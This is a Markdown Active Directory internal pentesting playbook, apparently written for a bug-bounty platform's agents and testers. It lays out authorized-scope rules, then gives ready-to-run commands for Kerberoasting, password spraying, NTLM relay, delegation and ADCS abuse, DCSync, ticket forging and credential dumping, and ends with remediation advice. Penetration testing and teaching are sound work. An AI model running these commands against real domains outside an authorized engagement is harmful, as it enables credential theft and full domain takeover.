# Active Directory & Internal Pentesting Playbook

Internal engagements and AD labs (GOAD, Vulnerable AD, DetectionLab, HTB/Proving Grounds) reward a repeatable path:
enumerate → get a foothold credential → map the domain with BloodHound → escalate via Kerberos/ACL/ADCS → reach Domain Admin.
This playbook is knowledge for BugMantri's agents and for you when you run authenticated/internal testing with your own tooling.

## 1. Pre-engagement & scope
- Written authorization and an explicit in-scope list of hosts, domains, IP ranges and accounts. Never touch out-of-scope systems.
- Ask for: domain name(s), forest/trust map, test account (ideally two: unprivileged user and a workstation admin), change windows, rate limits, and whether password spraying / poisoning is allowed.
- Record every credential, hash and ticket you obtain; keep an evidence log (command + output) for each finding.

## 2. Discovery (no credentials)
1. **Network/host discovery**: `nmap -sn <cidr>` for alive hosts; `nmap -sC -sV -p- <host>` on in-scope hosts. Look for 53 (DNS), 88 (Kerberos), 135/139/445 (SMB/RPC), 389/636 (LDAP/LDAPS), 464 (kpasswd), 3268/3269 (GC), 5985/5986 (WinRM), 3389 (RDP), 1433 (MSSQL), 88 over UDP.
2. **Domain controller identification**: DNS SRV lookups (`_kerberos._tcp`, `_ldap._tcp.dc._msdcs`), LDAP base naming contexts anonymous bind (`ldapsearch -x -H ldap://dc -s base namingContexts`), SMB signing status with `nxc smb <dc>`.
3. **Anonymous/guest exposure**: `nxc smb <targets> -u '' -p '' --shares`, `rpcclient -U '' -N <dc>` (enumdomusers, enumdomgroups), null LDAP queries, SMB share listing (`smbclient -L`). Check for readable shares (SYSVOL scripts, backups, IT shares).
4. **Users & groups without auth**: NetExec `--rid-brute` or `rpcclient querydispinfo` on DCs (may be rate-limited). Build usernames list for spraying.
5. **LLMNR/NBT-NS poisoning** (if permitted): Responder to capture NetNTLMv2 hashes from broadcast name resolution; relay or crack with hashcat -m 5600.
6. **SMB signing / relay opportunities**: `nxc smb <targets> --gen-relay-list unsigned.txt`; NTLM relay via impacket `ntlmrelayx.py` (LDAP/LDAPS/SMB targets). LDAPS relay = certificate-based takeover; SMB relay = code execution.

## 3. Foothold credential checks
With a username/password (or NT hash — pass-the-hash) validate reach:
- `nxc smb <targets> -u user -p pass -d DOMAIN`
- `nxc ldap <dc> -u user -p pass -d DOMAIN`
- `nxc winrm <targets> -u user -p pass -d DOMAIN` (WinRM access = remote shell `evil-winrm -i host -u user -p pass`)
- `nxc mssql <targets> -u user -p pass -d DOMAIN` (xp_cmdshell if sysadmin)
- Shares: `nxc smb <host> -u user -p pass --shares --dir`, `smbclient //host/share -U user`.

## 4. Domain enumeration & BloodHound collection
1. **BloodHound / SharpHound** (or `bloodhound-python -u user -p pass -d domain -ns <dc> -c All -zip`):
   - Collect Sessions, ACLs, Group memberships, Trusts, GPOs, Computers, Container.
   - Ingest into BloodHound and study: *Shortest path to Domain Admins*, *Kerberoastable users*, *AS-REP roastable users*, *Unconstrained delegation*, *ADCS certificate templates*, *Outbound object control*.
2. **You are here**: mark owned users/computers; find paths to Tier-0 assets (DCs, CA, ADFS, exchange).
3. **PowerView / ADSearch** for targeted queries (Get-DomainUser -SPN, Get-DomainUser -PreauthNotRequired, Get-DomainObjectAcl, Get-DomainObjectOwner, Get-DomainOU).

## 5. Kerberos attacks
- **AS-REP roasting** (users with DONT_REQ_PREAUTH): `impacket-GetNPUsers domain/ -dc-ip <dc> -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt` → `hashcat -m 18200`.
- **Kerberoasting** (SPN accounts, machine accounts too): `impacket-GetUserSPNs domain/user:pass -dc-ip <dc> -request -outputfile tgs.txt` → `hashcat -m 13100`.
- **Password spraying**: low-and-slow `nxc smb <dc> -u users.txt -p 'Season2025!' --continue-on-success` — respect lockout policy (`--pass-pol`).
- **Delegation abuse**:
  - Unconstrained delegation (computer `TRUSTED_FOR_DELEGATION`): compromise it, coerce a DC auth (`PetitPotam`/PrinterBug), capture TGT (`Rubeus monitor /dump` or `impacket-secretsdump`).
  - Constrained delegation: `getST.py -spn cifs/target domain/svc:pass -impersonate administrator`.
  - Resource-based constrained delegation (RBCD): create machine account (default `MachineAccountQuota=10`) via `addcomputer.py`, set `msDS-AllowedToActOnBehalfOfOtherIdentity` (`rbcd.py`), `getST.py -impersonate admin`.
  - S4U2Self/abuse via `Kerbute` / `impacket-getST`.
- **Ticket abuse**: pass-the-ticket (`KRB5CCNAME`), overpass-the-hash (`getTGT.py -hashes`), silver tickets (`ticketer.py` with machine hash), golden ticket (krbtgt hash — Domain Admin equivalent).
- **Targeted Kerberoasting**: if you have `GenericWrite` over a user without SPN, set an SPN, roast, then clear the SPN.

## 6. Access control (ACL) & privilege escalation
- **GenericAll / GenericWrite / WriteDACL / WriteOwner / AllExtendedRights / ForceChangePassword**:
  - ForceChangePassword: `rpcclient` `setuserinfo2 user 23 'NewPass1!'`.
  - GenericWrite over user: targeted Kerberoasting or logon script (if allowed).
  - WriteDACL: grant DCSync rights (`Add-DomainObjectAcl -Rights DCSync`) → `secretsdump.py domain/user:pass@dc`.
  - WriteOwner: take ownership, then WriteDACL.
  - GenericAll over computer: RBCD → admin.
  - GenericAll over group: add yourself, re-login and check new privileges.
- **Group nesting**: follow nested group memberships to Domain Admin / Enterprise Admin / Account Operators.
- **DCSync**: `impacket-secretsdump -just-dc-user krbtgt domain/user:pass@<dc>` → krbtgt hash, domain hashes, machine hashes.
- **GPO abuse**: `SharpGPOAbuse` / `gpo.py` — modify GPO linked to OU with user/computer objects you control; add local admin via Restricted Groups or immediate scheduled task.
- **Local admin → DC**: local admin on a workstation often has cached credentials (`lapsdump`, DPAPI secrets, `secretsdump` local), session tokens for domain admins (BloodHound sessions), or remote management tools (SCCM, GPO).
- **Session hunting**: `nxc smb <targets> -u user -p pass --sessions`, BloodHound session edges; steal desktop sessions with `dpapi`/token impersonation if admin.

## 7. ADCS (Certificate Services) — Certipy
1. `certipy find -u user@domain -p pass -dc-ip <dc> -vulnerable -stdout` — enumerates CAs, templates, ACLs.
2. Common escalations:
   - **ESC1**: template allows requester-supplied SAN + client authentication → `certipy req -u user@domain -p pass -ca <CA> -template <tpl> -upn administrator@domain` → authenticate with PFX (`certipy auth -pfx admin.pfx` → TGT + NT hash).
   - **ESC2/ESC3**: any-purpose / enrollment agent templates.
   - **ESC4**: write access to template → modify it (e.g. add ESC1 flags), then ESC1.
   - **ESC6/ESC7**: CA `EDITF_ATTRIBUTESUBJECTALTNAME2` or CA manager rights.
   - **ESC8**: NTLM relay to HTTP enrollment endpoint (`certipy relay` / `ntlmrelayx.py -t http://ca/certsrv/certfnsh.asp -smb2support --adcs --template DomainController`) → certificate for DC → DCSync.
3. Manage certificates: `certipy auth -pfx cert.pfx -dc-ip <dc>` (gives TGT + NT hash if DC/account).

## 8. Lateral movement & credential extraction
- `impacket-psexec`, `wmiexec.py`, `smbexec.py`, `atexec.py`, `evil-winrm`, WinRM `nxc winrm ... -X 'cmd'`, RDP with recovered creds.
- On a compromised host: `secretsdump.py -sam -security -system` (local secrets, cached domain creds, LSA secrets, DPAPI), `lazagne`, browser credentials, SSH keys, config files with service passwords (hunt `unattend.xml`, `sysprep`, `web.config`, PowerShell history, scheduled tasks).
- Pivot with `ligolo-ng`, `chisel`, or SSH tunnels to reach segmented networks *inside scope only*.

## 9. Trusts & forest
- Enumerate trusts: `nxc ldap <dc> -u user -p pass -M enum_trusts` or PowerView `Get-DomainTrust`.
- SID history / trust key extraction (if DA in child): `secretsdump -just-dc` trust keys → forge inter-realm tickets (`ticketer.py -domain child -domain-sid ... -extra-sid ...`).
- Foreign group memberships from BloodHound.

## 10. Reporting & impact
- For every finding: exact command, proof output, the privilege obtained, and business impact (e.g. "domain user → Domain Admin in 4 steps via Kerberoastable svc-sql + ACL WriteDACL").
- Include attack path diagram (BloodHound screenshot), remediation: remove SPNs/unnecessary delegation, rotate krbtgt twice, set `ms-DS-MachineAccountQuota=0`, enforce LDAP signing/channel binding, disable LLMNR/NBT-NS, tiered admin model, LAPS, ADCS template hardening, least-privilege ACL cleanup.

## 11. Tool quick reference (all free / open source)
| Purpose | Tool |
|---|---|
| AD graph & paths | BloodHound, SharpHound, bloodhound-python |
| Network/SMB/LDAP/WinRM ops | NetExec, Impacket, smbclient, ldapsearch, evil-winrm |
| Kerberos abuse | Impacket (GetNPUsers, GetUserSPNs, getST, ticketer), Kerbute, Rubeus |
| ADCS | Certipy |
| Poisoning / relay | Responder, ntlmrelayx.py, mitm6 |
| Credential extraction | secretsdump.py, mimikatz, lazagne |
| Hashing | hashcat, john |
| Labs | GOAD, Vulnerable AD, DetectionLab, Cyber Range Builder, HackTheBox |

## 12. Learning resources
Motasem Hamdan's Windows Server & AD pentesting series, Microsoft AD DS Fundamentals, HackTricks AD methodology, Orange Cyberdefense AD mindmaps, The Hacker Recipes, Swisskyrepo InternalAllTheThings, Orange Cyberdefense GOAD, DetectionLab, Vulnerable AD — all linked on BugMantri's **Resources & Labs** page.
